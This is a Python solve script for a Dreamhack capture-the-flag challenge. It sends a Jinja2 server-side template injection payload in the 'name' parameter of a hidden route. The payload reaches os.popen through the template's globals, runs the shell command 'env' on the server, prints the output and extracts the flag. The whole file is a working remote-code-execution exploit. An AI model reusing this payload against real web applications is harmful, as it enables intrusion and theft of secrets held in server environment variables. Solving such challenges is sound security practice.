import requests
import re
import html

url = 'http://host3.dreamhack.games:20778'
s = requests.Session()

cmd = 'env'

res = s.get(f'{url}/7a8b9c2d1e', params={
    'name': "{{ self.__init__.__globals__.__builtins__['__import__']('os').popen('%s').read() }}" % cmd
})

print(html.unescape(res.text))

flag = re.findall(r'DH{.+?}', res.text)[0]
print("Flag:", flag)